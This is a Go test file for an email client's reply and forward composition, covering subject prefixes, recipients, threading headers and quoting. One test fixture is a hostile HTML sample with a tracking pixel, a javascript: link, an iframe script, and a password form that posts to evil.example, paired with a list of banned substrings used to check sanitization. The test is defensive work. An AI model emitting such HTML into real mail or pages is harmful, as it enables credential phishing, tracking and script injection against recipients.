package compose_test

import (
	"net/mail"
	"strings"
	"testing"
	"time"

	"git.assilvestrar.club/lourenco/squaresphere/internal/compose"
)

// origDate is the fixed original-message date the quoting tests pin.
var origDate = time.Date(2026, time.March, 4, 10, 30, 0, 0, time.UTC)

// replyTarget builds a ReplyTarget with the given From body and a Message-ID.
func replyTarget(t *testing.T, text, html string) compose.ReplyTarget {
	t.Helper()
	return compose.ReplyTarget{
		From:      []*mail.Address{mustAddress(t, "Bob <bob@example.test>")},
		To:        []*mail.Address{mustAddress(t, "Alice <alice@example.test>")},
		Cc:        []*mail.Address{mustAddress(t, "Carol <carol@example.test>")},
		Subject:   "Original subject",
		Date:      origDate,
		MessageID: "orig-123@example.test",
		Text:      text,
		HTML:      html,
	}
}

func TestReplySubjectNormalizesPrefixes(t *testing.T) {
	tests := map[string]string{
		"Original subject":      "Re: Original subject",
		"Re: Original subject":  "Re: Original subject",
		"RE: Original subject":  "Re: Original subject",
		"Re: Re: Original":      "Re: Original",
		"Fwd: Original subject": "Re: Original subject",
		"FW: Re: Original":      "Re: Original",
		"":                      "Re:",
		"Re:":                   "Re:",
	}
	for in, want := range tests {
		if got := compose.ReplySubject(in); got != want {
			t.Errorf("ReplySubject(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestForwardSubjectNormalizesPrefixes(t *testing.T) {
	tests := map[string]string{
		"Original subject":  "Fwd: Original subject",
		"Fwd: Original":     "Fwd: Original",
		"RE: Original":      "Fwd: Original",
		"Fwd: Fw: Original": "Fwd: Original",
		"":                  "Fwd:",
		"Fwd:":              "Fwd:",
	}
	for in, want := range tests {
		if got := compose.ForwardSubject(in); got != want {
			t.Errorf("ForwardSubject(%q) = %q, want %q", in, got, want)
		}
	}
}

// TestReplyPrefillsRecipientsAndThreads pins the reply essentials: To is the
// original From, Cc is empty, the subject is prefixed once, and the threading
// headers carry the original Message-ID (References appends it to any chain).
func TestReplyPrefillsRecipientsAndThreads(t *testing.T) {
	orig := replyTarget(t, "Hello\nplain body", "")
	orig.References = []string{"root@example.test"}

	msg := compose.Reply("alice@example.test", orig, false)

	if len(msg.To) != 1 || msg.To[0].Address != "bob@example.test" {
		t.Errorf("reply To = %v, want bob@example.test", msg.To)
	}
	if len(msg.Cc) != 0 {
		t.Errorf("reply Cc = %v, want empty", msg.Cc)
	}
	if msg.Subject != "Re: Original subject" {
		t.Errorf("reply subject = %q, want Re: Original subject", msg.Subject)
	}
	if got := fieldValue(msg, "In-Reply-To"); got != "<orig-123@example.test>" {
		t.Errorf("In-Reply-To = %q, want <orig-123@example.test>", got)
	}
	if got := fieldValue(msg, "References"); got != "<root@example.test> <orig-123@example.test>" {
		t.Errorf("References = %q, want the chain plus the original id", got)
	}
}

// TestReplyPrefersReplyTo proves a Reply-To wins over From.
func TestReplyPrefersReplyTo(t *testing.T) {
	orig := replyTarget(t, "body", "")
	orig.ReplyTo = []*mail.Address{mustAddress(t, "List <list@example.test>")}

	msg := compose.Reply("alice@example.test", orig, false)

	if len(msg.To) != 1 || msg.To[0].Address != "list@example.test" {
		t.Errorf("reply To = %v, want the Reply-To address", msg.To)
	}
}

// TestReplyAllCopiesToAndCcMinusSelf pins reply-all: original To and Cc join Cc,
// minus the account itself and anyone already on To, without duplicates.
func TestReplyAllCopiesToAndCcMinusSelf(t *testing.T) {
	orig := replyTarget(t, "body", "")
	// Put the account itself on the original To and a duplicate on Cc.
	orig.To = []*mail.Address{
		mustAddress(t, "Alice <alice@example.test>"),
		mustAddress(t, "Dan <dan@example.test>"),
	}
	orig.Cc = []*mail.Address{
		mustAddress(t, "Carol <carol@example.test>"),
		mustAddress(t, "Dan <dan@example.test>"),
	}

	msg := compose.Reply("alice@example.test", orig, true)

	if len(msg.To) != 1 || msg.To[0].Address != "bob@example.test" {
		t.Errorf("reply-all To = %v, want bob@example.test", msg.To)
	}
	got := addressSet(msg.Cc)
	want := map[string]bool{"carol@example.test": true, "dan@example.test": true}
	if len(msg.Cc) != len(want) {
		t.Fatalf("reply-all Cc = %v, want exactly %v", got, want)
	}
	for addr := range want {
		if !got[addr] {
			t.Errorf("reply-all Cc missing %s: %v", addr, got)
		}
	}
}

// TestReplyQuotesPlainSource pins the plain path: an attribution line and every
// body line quoted with "> ", and no HTML alternative.
func TestReplyQuotesPlainSource(t *testing.T) {
	orig := replyTarget(t, "Hello\n\nplain body", "")

	msg := compose.Reply("alice@example.test", orig, false)

	if !strings.Contains(msg.Text, `"Bob" <bob@example.test> wrote:`) {
		t.Errorf("plain quote is missing the attribution:\n%s", msg.Text)
	}
	if !strings.Contains(msg.Text, "On Wed, 04 Mar 2026 10:30:00 +0000") {
		t.Errorf("plain quote is missing the quoted date:\n%s", msg.Text)
	}
	for _, want := range []string{"> Hello", ">", "> plain body"} {
		if !strings.Contains(msg.Text, want) {
			t.Errorf("plain quote missing %q:\n%s", want, msg.Text)
		}
	}
	if msg.HTML != "" {
		t.Errorf("plain-only source produced an HTML part: %q", msg.HTML)
	}
}

// TestReplyQuotesHTMLSource pins the HTML path: a plain rendering and an HTML
// blockquote, so the reply is a proper plain/HTML pair per ADR-0008.
func TestReplyQuotesHTMLSource(t *testing.T) {
	orig := replyTarget(t, "", "<p>Hello <b>HTML</b> body</p>")

	msg := compose.Reply("alice@example.test", orig, false)

	if !strings.Contains(msg.Text, "> Hello *HTML* body") {
		t.Errorf("HTML source's plain rendering is missing the quoted text:\n%s", msg.Text)
	}
	if !strings.Contains(msg.HTML, "<blockquote>") || !strings.Contains(msg.HTML, "<p>Hello <b>HTML</b> body</p>") {
		t.Errorf("HTML quote is missing the blockquote or original body:\n%s", msg.HTML)
	}
}

// quotedPayload is the adversarial original HTML the quote tests attack with:
// a tracking pixel, a javascript: link, a CSS url() load, an iframe srcdoc and
// a credential form — the primitives a reply would otherwise re-emit to its
// recipients under the user's own identity (sanitization review P1-1).
const quotedPayload = `<p>Account notice</p>` +
	`<img src="https://evil.example/pixel.png" width="1" height="1">` +
	`<a href="javascript:alert(1)">verify</a>` +
	`<div style="background-image: url(https://evil.example/bg.png)">panel</div>` +
	`<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>` +
	`<form action="https://evil.example/steal"><input name="password"></form>`

// quotedSurvivors are the substrings that must never reach a quote: an image
// (a remote pixel or an unattached cid: reference), a script URL, a CSS load,
// an iframe, a form or an input.
var quotedSurvivors = []string{
	"pixel.png", "<img", "javascript:", "url(", "<iframe", "srcdoc", "<form", "<input",
}

// assertQuoteIsClean fails when html still carries any laundering primitive.
func assertQuoteIsClean(t *testing.T, html string) {
	t.Helper()
	for _, banned := range quotedSurvivors {
		if strings.Contains(html, banned) {
			t.Errorf("quote kept %q:\n%s", banned, html)
		}
	}
}

// TestReplyAndForwardQuotesAreSanitized proves the HTML quote the user is
// prefilled with — and therefore the message they send unchanged — carries none
// of the original's laundering primitives, while the attribution and the
// blockquote structure still say who wrote what.
func TestReplyAndForwardQuotesAreSanitized(t *testing.T) {
	builders := map[string]func(orig compose.ReplyTarget) string{
		"reply":   func(orig compose.ReplyTarget) string { return compose.Reply("alice@example.test", orig, false).HTML },
		"forward": func(orig compose.ReplyTarget) string { return compose.Forward(orig).HTML },
	}
	for name, build := range builders {
		t.Run(name, func(t *testing.T) {
			html := build(replyTarget(t, "", quotedPayload))

			assertQuoteIsClean(t, html)
			for _, want := range []string{"<blockquote>", "</blockquote>", "<p>Account notice</p>", "<div>panel</div>"} {
				if !strings.Contains(html, want) {
					t.Errorf("sanitized quote lost %q:\n%s", want, html)
				}
			}
		})
	}
}

// TestReplyQuoteKeepsBenignStructure proves sanitizing the quote does not
// mangle everyday mail: paragraphs, emphasis, a link and a list all survive
// inside the blockquote, under the attribution line.
func TestReplyQuoteKeepsBenignStructure(t *testing.T) {
	orig := replyTarget(t, "", `<p>Hello <b>bold</b> and <em>italic</em> from `+
		`<a href="https://example.test/post">the thread</a>.</p><ul><li>first</li></ul>`)

	msg := compose.Reply("alice@example.test", orig, false)

	for _, want := range []string{
		`&#34;Bob&#34; &lt;bob@example.test&gt; wrote:</p>`,
		"<blockquote>",
		`<p>Hello <b>bold</b> and <em>italic</em> from <a href="https://example.test/post"`,
		"<ul><li>first</li></ul>",
		"</blockquote>",
	} {
		if !strings.Contains(msg.HTML, want) {
			t.Errorf("benign quote lost %q:\n%s", want, msg.HTML)
		}
	}
}

// TestReplyPlainQuoteStaysUnsanitized pins the plain alternative: it is the
// html2text rendering of the raw HTML, quoted line by line as text. Nothing can
// be laundered through text, so the sanitizer is deliberately not applied here.
func TestReplyPlainQuoteStaysUnsanitized(t *testing.T) {
	msg := compose.Reply("alice@example.test", replyTarget(t, "", quotedPayload), false)

	for _, want := range []string{"> Account notice", ">", "> panel"} {
		if !strings.Contains(msg.Text, want) {
			t.Errorf("plain quote of an HTML source lost %q:\n%s", want, msg.Text)
		}
	}
}

// TestForwardHeaderBlockAndBody pins the forward: no recipients, a Fwd: subject,
// and a body carrying the original header block plus the quoted text.
func TestForwardHeaderBlockAndBody(t *testing.T) {
	orig := replyTarget(t, "forwarded body", "")

	msg := compose.Forward(orig)

	if len(msg.To) != 0 || len(msg.Cc) != 0 {
		t.Errorf("forward prefilled recipients: To=%v Cc=%v", msg.To, msg.Cc)
	}
	if msg.Subject != "Fwd: Original subject" {
		t.Errorf("forward subject = %q, want Fwd: Original subject", msg.Subject)
	}
	for _, want := range []string{
		"---------- Forwarded message ----------",
		"From: \"Bob\" <bob@example.test>",
		"Subject: Original subject",
		"To: \"Alice\" <alice@example.test>",
		"> forwarded body",
	} {
		if !strings.Contains(msg.Text, want) {
			t.Errorf("forward body missing %q:\n%s", want, msg.Text)
		}
	}
	if fieldValue(msg, "In-Reply-To") != "" {
		t.Errorf("forward set In-Reply-To, want it absent")
	}
}

// TestWriteReplyThreadsHeaders writes a built reply and reads it back, proving
// the threading headers reach the wire with the values the tests assert.
func TestWriteReplyThreadsHeaders(t *testing.T) {
	orig := replyTarget(t, "quoted", "")
	msg := compose.Reply("alice@example.test", orig, false)

	e := build(t, msg)

	if got := e.Header.Get("In-Reply-To"); got != "<orig-123@example.test>" {
		t.Errorf("written In-Reply-To = %q, want <orig-123@example.test>", got)
	}
	if got := e.Header.Get("References"); got != "<orig-123@example.test>" {
		t.Errorf("written References = %q, want <orig-123@example.test>", got)
	}
	if got, _ := e.Header.Text("Subject"); got != "Re: Original subject" {
		t.Errorf("written Subject = %q, want Re: Original subject", got)
	}
}

// fieldValue returns the value of the first extra header field with key.
func fieldValue(msg *compose.Message, key string) string {
	for _, f := range msg.Headers {
		if f.Key == key {
			return f.Value
		}
	}
	return ""
}

// addressSet renders an address list as a set of bare addresses.
func addressSet(addrs []*mail.Address) map[string]bool {
	out := make(map[string]bool, len(addrs))
	for _, a := range addrs {
		out[a.Address] = true
	}
	return out
}
